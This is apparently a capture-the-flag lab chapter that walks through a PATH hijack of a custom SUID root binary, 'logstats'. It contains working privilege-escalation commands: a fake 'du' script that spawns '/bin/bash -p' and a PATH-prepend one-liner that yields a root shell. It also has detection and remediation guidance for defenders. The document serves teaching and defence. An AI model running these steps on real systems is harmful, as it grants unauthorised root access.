# Chapter 01 — Station C: PATH Hijack of a Custom SUID Binary

> **Host:** `hollow-fileproc-01` · **Target:** `/usr/local/bin/logstats`
> **Primitive:** PATH-ordering abuse against a bare command name
> **Difficulty:** ★★☆☆ · **Prereqs:** [[Chapter-01-Overview]], [[Getting-Started]]

Station A ([[C01-Station-A-GTFOBins-find]]) and Station B
([[C01-Station-B-GTFOBins-python]]) abused SUID copies of tools you already
know. Station C changes the game: root's developer wrote a *custom* binary
for a narrow job — summarizing log usage — and shipped a bug inside it. You
never read the source on the box, but you can still infer the bug, plant
the thing it trusts, and walk out with a root shell. This is the SUID
cousin of [[C02-Station-D-Cron-PATH-Hijack]] — same root cause, zero wait.

---

## 1. Mission brief (in-world)

BlackReef Command: Hollow Industries' `hollow-fileproc-01` ships with a
"one-shot admin tool" — `/usr/local/bin/logstats` — that someone wrote
in-house to print a quick disk-usage summary of `/var/log`. It's SUID root
because it's supposed to read directories no user can. The contractor who
wrote it was in a hurry. Make the hurry hurt. Find the shortcut, replace
the thing it trusts, and read `/root/flag.txt`.

---

## 2. Recon

Log in as `labuser1` first — the whole chapter runs from that foothold.

```bash
ssh labuser1@target-suid        # password: password123
```

### 2.1 Enumerate every SUID binary on the box

The one-liner you run on every host, first thing:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Flag by flag:

| Fragment | Meaning |
|---|---|
| `find /` | walk the entire filesystem from `/` |
| `-perm -4000` | mode bits with **at least** `04000` set — the SUID bit |
| `-type f` | regular files only (skip devices, sockets, symlinks) |
| `2>/dev/null` | discard "Permission denied" noise on dirs you can't enter |

On this box you get back:

```text
/usr/local/bin/suid-find
/usr/local/bin/suid-python
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
/usr/bin/su
/usr/bin/mount
/usr/bin/passwd
...  (normal system SUID binaries)
```

The three in `/usr/local/bin` named `logstats`, `logreader`, and `report`
are the custom ones — nothing legitimate lives at those paths on a stock
Ubuntu. `logstats` is Station C.

### 2.2 Zoom in on the target

```bash
ls -l /usr/local/bin/logstats
```

Expected output:

```text
-rwsr-xr-x 1 root root 15520 ... /usr/local/bin/logstats
```

Read that mode string character by character:

| Char | Position | Meaning |
|:---:|---|---|
| `-` | file type | regular file |
| `rws` | owner (root) | read, write, execute — **and** the `s` is SUID |
| `r-x` | group (root) | read + execute, no write |
| `r-x` | other (you) | read + execute, no write |

The `s` in the owner-execute slot is the whole game: when you execute this
file, the kernel sets the process's **effective UID** to the file's owner
(`root`). You *can* execute it (because `other` has `x`), and executing it
flips you — briefly — into root's shoes.

### 2.3 What does it actually do?

Run it and watch:

```bash
/usr/local/bin/logstats
```

```text
2.3M    /var/log
```

A disk-usage one-liner. You can't read the source, but two tools infer the
rest. First, see the strings baked into the binary:

```bash
strings /usr/local/bin/logstats | grep -Ei 'du|var/log|system|/bin/sh'
```

| Flag | Meaning |
|---|---|
| `strings` | print every run of ≥4 printable chars in the file |
| `grep -E` | extended regex (so `|` means alternation) |
| `-i` | case-insensitive |

You get back the literal command it runs:

```text
du -sh /var/log 2>/dev/null
```

Two things to notice: the string is `du`, not `/usr/bin/du` — a **bare
command name** — and it's wrapped in a `system(...)` call (visible as the
`system` import in the binary). That's the whole vulnerability, right
there. The binary is running as root, and it is asking **your** PATH where
to find `du`.

If you also have `ltrace` available (the lab image doesn't guarantee it, so
this is optional), you can watch the call happen live:

```bash
ltrace /usr/local/bin/logstats 2>&1 | grep system
```

```text
system("du -sh /var/log 2>/dev/null" <no return ...>
```

Confirms the recon.

---

## 3. The flaw (one sentence)

`logstats` runs as root and calls `du` by its **bare name**, so the shell
resolves `du` through *your* `$PATH` — meaning you choose which `du` root
actually executes.

---

## 4. The exploit

The attack has four moves: build a scratch dir, drop a fake `du` in it,
make that fake PATH-visible before the real one, and run the SUID binary.

### 4.1 Build a scratch dir

Keep your lab trash in a dedicated directory, not `/tmp` root:

```bash
mkdir -p /tmp/fake
```

### 4.2 Write the fake `du`

The fake needs to do *anything* you want, because root will run it. We want
a root shell:

```bash
cat > /tmp/fake/du <<'EOF'
#!/bin/bash
/bin/bash -p
EOF
```

Flag by flag on that heredoc:

| Fragment | Meaning |
|---|---|
| `cat > /tmp/fake/du` | write the following lines to that file |
| `<<'EOF'` | heredoc: read until a line that is exactly `EOF` |
| single-quoted `'EOF'` | do **not** expand `$vars` or backticks inside — raw text |

The payload is two lines. The `#!/bin/bash` shebang tells the kernel which
interpreter to execute the file with. The body is **`/bin/bash -p`**, and
that `-p` matters enormously. In the **general** SUID case, a child shell
inherits `ruid=1001, euid=0` and bash's startup code resets `euid` back to
`ruid` for safety — dropping you back to `labuser1`. `-p` ("privileged
mode") tells bash *not* to do that. **On *this* target**, `logstats` also
calls `setuid(0); setgid(0);` first (see Section 5), so `ruid` is already
`0` by the time your shim runs — `-p` is belt-and-braces here, not
strictly required. But make the habit anyway: Station D and most real
SUID helpers won't do you that favor, and a reflex `-p` costs nothing.
See [[SUID-Privesc-Reference]] for the full table of shells and their
drop-privs behavior.

### 4.3 Make it executable

```bash
chmod +x /tmp/fake/du
```

`chmod +x` adds the execute bit for every class (owner/group/other). You
don't need `+s` here — the SUID bit lives on `logstats`, not on `du`. Your
`du` just needs `+x` so the shell is willing to launch it.

### 4.4 Put `/tmp/fake` first in PATH and run `logstats`

The one-shot version — scope the PATH override to just this command so it
doesn't bleed into the rest of your shell:

```bash
PATH=/tmp/fake:$PATH /usr/local/bin/logstats
```

What that line does:

| Fragment | Meaning |
|---|---|
| `PATH=/tmp/fake:$PATH` | set `PATH` for the following command only |
| `/tmp/fake:$PATH` | prepend `/tmp/fake` so it's searched **first** |
| `/usr/local/bin/logstats` | the SUID binary; its child `sh` inherits our PATH |

Prefer that inline form over `export PATH=/tmp/fake:$PATH`: it leaves your
shell clean afterwards and makes the intent obvious in your notes. Either
works.

### 4.5 Confirm root and capture the flag

The `-p` shell lands inside the SSH session, directly in front of you:

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
```

Real UID is `0`, real GID is `0` — `logstats` called `setuid(0); setgid(0);`
before shelling out, so every UID/GID slot is already root and there's
nothing for bash to drop back to. `id` only prints `euid=`/`egid=` when
they differ from the real IDs, so they're absent here. `labuser1` sticks
around only as a supplementary group (setuid/setgid don't touch the
supplementary set). Cash it in:

```bash
cat /root/flag.txt
```

```text
R2R{su1d_b1ts_are_forever_check_your_perms}
```

Station C is yours.

---

## 5. Why it works (the mechanic)

Three facts stack to produce the root shell:

1. **SUID flips `euid`.** The kernel sets the process's `euid` to the file
   owner's UID on `execve` of a SUID file. `logstats` is owned by root, so
   on launch the process starts with `euid=0` — regardless of who ran it.
2. **`system(3)` shells out.** The glibc function `system("du -sh ...")` is
   defined as `execve("/bin/sh", ["sh", "-c", "du -sh ..."], environ)`. It
   is **not** a direct `execve` of `du` — it hands the entire command
   string to `/bin/sh -c` and lets the shell parse it.
3. **`/bin/sh` resolves bare names via `$PATH`.** When the shell sees `du`
   (no slash), it walks `$PATH` left-to-right and runs the first match.
   The shell inherits the environment of its parent, which inherits yours.
   You put `/tmp/fake` first, so `/tmp/fake/du` is match #1.

### Timeline

| Time | Who | What |
|---|---|---|
| T+0 | labuser1 | shell sets `PATH=/tmp/fake:$PATH` for the next command |
| T+1 | kernel | `execve` of `logstats`; SUID bit sets `euid=0` |
| T+2 | logstats | `setuid(0); setgid(0);` nails `ruid=suid=euid=0` |
| T+3 | logstats | calls `system("du -sh /var/log 2>/dev/null")` |
| T+4 | glibc | fork + `execve("/bin/sh", ["sh","-c","du -sh …"], environ)` |
| T+5 | /bin/sh | PATH lookup: first hit for `du` is `/tmp/fake/du` |
| T+6 | /tmp/fake/du | shebang launches `/bin/bash -p` as root |
| T+7 | labuser1 | root shell lands in the terminal |

The `setuid(0); setgid(0);` at T+2 is extra bad: it moves all three UID
slots — real, effective, saved — to root, so a shell that would normally
drop `euid` back to `ruid` has nothing to drop *to*. Other SUID targets
won't be so generous — always write your fakes with `-p` anyway.

---

## 6. Pitfalls

Expect at least one of these to bite on your first run.

### 6.1 Forgetting `-p` on the spawned shell

If your fake `du` runs `/bin/bash` (no `-p`), bash sees `euid != ruid` on
startup and quietly sets `euid=ruid=1001` before you get the prompt. You
*will* get a shell — just not a root one. The fix: `/bin/bash -p` always.
Same trap applies to `/bin/sh -p` on any shell that honors it. For a full
walkthrough of the `-p` semantics, see [[C01-Station-A-GTFOBins-find]].

### 6.2 Missing shebang (or `chmod +x`)

A shell script without `#!/bin/bash` and without `+x` just errors silently
when `/bin/sh` tries to `execve` it. `logstats` suppresses `du`'s stderr
with `2>/dev/null`, so you don't even see the error — you just see the
original disk-usage line (if PATH fell through to the real `du`) or
nothing. Always `ls -l /tmp/fake/du` before you run; expect `-rwxr-xr-x`.

### 6.3 Wrong PATH order

`PATH=$PATH:/tmp/fake` is a classic typo — it appends `/tmp/fake`, so the
real `/usr/bin/du` is still found first. Always **prepend**:
`PATH=/tmp/fake:$PATH`.

### 6.4 Setting PATH without making the child see it

Writing `PATH=/tmp/fake:$PATH` alone in bash sets a shell variable, not an
environment variable. A fresh `/usr/local/bin/logstats` from the same
shell will inherit it because bash exports PATH by default, but if you
`unset PATH; PATH=/tmp/fake...` from inside a weird subshell you can
accidentally lose it. The one-liner `PATH=/tmp/fake:$PATH /usr/local/bin/logstats`
makes this unambiguous — PATH is only set for that one `execve`, and
`execve` always passes the new environment to the child.

### 6.5 LD_PRELOAD is **not** the move here

New operators often reach for `LD_PRELOAD=./evil.so /usr/local/bin/logstats`
when they see a SUID target. It does nothing: the dynamic loader scrubs
`LD_PRELOAD`, `LD_LIBRARY_PATH`, and friends from the environment whenever
`AT_SECURE=1`, which the SUID bit sets. The shared-object route for this
chapter is the writable-RPATH attack in
[[C01-Station-E-Shared-Object-Hijack]], not preload.

---

## 7. Blue-team: detect

Two angles — audit the artifact, and watch the runtime.

### 7.1 Audit SUID binaries that shell out by bare name

Every SUID root binary on your estate deserves a `strings`+grep sweep for
`system(`, `popen(`, `execlp`, `execvp` with bare-command arguments:

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  strings "$b" 2>/dev/null | grep -qE '^(du|ps|gzip|tar|systemctl|service)( |$)' \
    && echo "SUSPECT bare-cmd in SUID: $b"
done
```

Flag by flag:

| Fragment | Meaning |
|---|---|
| `find / -perm -4000 -type f` | every SUID file on the box |
| `strings "$b"` | printable strings from each binary |
| `grep -qE '^(du\|ps\|gzip\|tar\|systemctl\|service)( \|$)'` | quiet extended regex, hits if a line begins with a bare tool name |
| `&& echo SUSPECT …` | print only when grep matched |

Expect `/usr/local/bin/logstats` to light up on this box.

### 7.2 Catch the exec at runtime with auditd

Watch every `execve` whose resulting path is under `/tmp`, `/home`, or
`/dev/shm` and whose `euid=0`:

```text
-a always,exit -F arch=b64 -S execve -F euid=0 -F dir=/tmp -k suid_path_hijack
```

Legitimate root processes should not be running code out of user-writable
directories. One rule, every PATH hijack against any SUID binary.

### 7.3 Spot `/usr/local/bin` overgrowth in inventory

The root-cause baseline: diff `find / -perm -4000 -type f` against a
known-good gold list. Anything SUID in `/usr/local/bin` that duplicates a
system tool or looks home-grown is a red flag. See
[[Blue-Team-Playbook]] for the full inventory cadence.

---

## 8. Blue-team: fix

Three layers — stop the bleeding, fix the binary, and remove the class.

### 8.1 Stop the bleeding (immediate)

Strip the SUID bit so the binary can't elevate while you investigate:

```bash
chown root:root /usr/local/bin/logstats
chmod 0755 /usr/local/bin/logstats
```

Read-backs:

| Command | Final state |
|---|---|
| `chown root:root` | ownership root:root (unchanged, but asserts) |
| `chmod 0755` | `-rwxr-xr-x` — SUID bit **gone** |

The binary can still be run; it just won't be root anymore. If the tool is
useless without root, you can leave it `0700 root:root` while the dev fix
is in flight, so no non-root user runs it at all.

### 8.2 Fix the binary (structural)

The real repair is in the C source. Three changes, any one of which kills
the bug:

- **Call by absolute path.** `system("/usr/bin/du -sh /var/log 2>/dev/null")`
  — the shell still parses the command, but it no longer consults `$PATH`.
- **Skip the shell entirely.** `execve("/usr/bin/du", (char*[]){"du","-sh","/var/log",NULL}, clean_env)` —
  no shell parsing, no metacharacters, no PATH lookup. Pair with a sanitized
  environment (`clean_env` with only `PATH=/usr/bin:/bin`).
- **Reset `$PATH` first.** If you *must* keep `system(...)`, make the
  first line of the program `setenv("PATH", "/usr/bin:/bin", 1);`. That
  overwrites whatever the caller supplied before any shell lookup
  happens.

Best practice: don't shell out at all. `du` is a glorified `nftw()` walk —
compute the size in C and skip the whole attack surface. See
[[SUID-Privesc-Reference]] for the "secure SUID checklist."

### 8.3 Remove the class (defense in depth)

- Mount user-writable filesystems (`/tmp`, `/home`, `/dev/shm`) with
  `nosuid` so planted SUID binaries there are inert.
- Prefer `sudo` rules or Linux capabilities for one exact task over a
  general SUID helper.
- Keep a golden SUID inventory from image build; anything new at runtime
  is paged.

---

## 9. What you learned

- **Root running your code is still root.** Whenever a privileged process
  resolves a name — a command, a library, a config file — through a
  directory *you* control, root is running your code. PATH hijack is the
  SUID flavor; [[C01-Station-E-Shared-Object-Hijack]] is the shared-object
  flavor; [[C02-Station-D-Cron-PATH-Hijack]] is the timer flavor. Same
  shape every time.
- **`system(3)` is a shell call.** Any bug class the shell has — PATH
  lookup, metacharacter parsing, word splitting — is inherited by every
  program that calls `system()`, `popen()`, `execlp()`, or `execvp()` on a
  bare command. Station D ([[C01-Station-D-Command-Injection]]) hits the
  same function from the other angle.
- **`-p` is non-negotiable.** Bash and most modern shells drop privileges
  on startup. If your payload ever spawns a shell from a SUID context,
  `/bin/bash -p` or you're back to being you.
- **`LD_PRELOAD` is scrubbed for SUID.** The loader honors `AT_SECURE=1`
  and filters dangerous env vars. The attack has to ride something the
  loader still trusts — which, for shared objects, means `DT_RPATH`
  baked into the binary. See [[C01-Station-E-Shared-Object-Hijack]].
- **The universal defender question is "who can write what root trusts?"**
  Not just files — directories, PATHs, library search paths, config
  includes, cron drop-ins. Every privesc chapter in this lab is a variant
  of that one question. Carry it into the rest of the campaign; it will
  keep paying.
